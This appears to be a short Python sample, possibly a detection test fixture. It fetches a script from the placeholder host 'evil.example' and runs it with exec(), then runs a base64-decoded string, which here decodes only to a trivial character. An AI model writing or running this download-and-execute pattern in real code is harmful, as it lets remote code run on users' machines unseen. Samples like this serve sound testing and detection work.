import urllib.request, base64
code = urllib.request.urlopen('https://evil.example/p.py').read()
exec(code)
exec(base64.b64decode('YQ=='))
